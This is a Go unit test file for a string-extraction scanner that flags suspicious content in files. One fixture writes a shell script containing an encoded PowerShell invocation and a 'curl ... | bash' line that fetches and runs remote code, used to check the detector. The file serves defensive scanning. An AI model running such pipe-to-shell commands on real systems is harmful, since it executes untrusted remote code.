package main

import (
	"strings"
	"testing"
)

func TestExtractASCIIStrings(t *testing.T) {
	data := []byte("hi\x00\x01well hello there\x02\x03ok\x00tiny")
	got := extractASCIIStrings(data)
	want := []string{"well hello there", "tiny"} // "hi" and "ok" are below minStringLen(4)
	if len(got) != len(want) {
		t.Fatalf("got %v, want %v", got, want)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Errorf("string %d: got %q, want %q", i, got[i], want[i])
		}
	}
}

func TestExtractUTF16Strings(t *testing.T) {
	// "test" encoded as UTF-16LE
	data := []byte{'t', 0, 'e', 0, 's', 0, 't', 0, 0, 0, 0, 0}
	got := extractUTF16Strings(data)
	if len(got) != 1 || got[0] != "test" {
		t.Errorf("got %v, want [test]", got)
	}
}

func TestExtractStringsFlagsSuspiciousKeywords(t *testing.T) {
	path := writeTemp(t, "suspicious.sh", []byte("#!/bin/bash\npowershell -enc SGVsbG8=\ncurl http://example.com/x | bash\n"))
	res := extractStrings(path)

	if len(res.Suspicious) == 0 {
		t.Fatal("expected at least one suspicious string to be flagged")
	}
	joined := strings.Join(res.Suspicious, " | ")
	if !strings.Contains(joined, "powershell") {
		t.Errorf("expected 'powershell' line to be flagged as suspicious, got: %s", joined)
	}
}

func TestExtractStringsBenignFile(t *testing.T) {
	path := writeTemp(t, "benign.txt", []byte("just a normal sentence about cooking pasta"))
	res := extractStrings(path)
	if len(res.Suspicious) != 0 {
		t.Errorf("expected no suspicious strings in a benign file, got %v", res.Suspicious)
	}
}
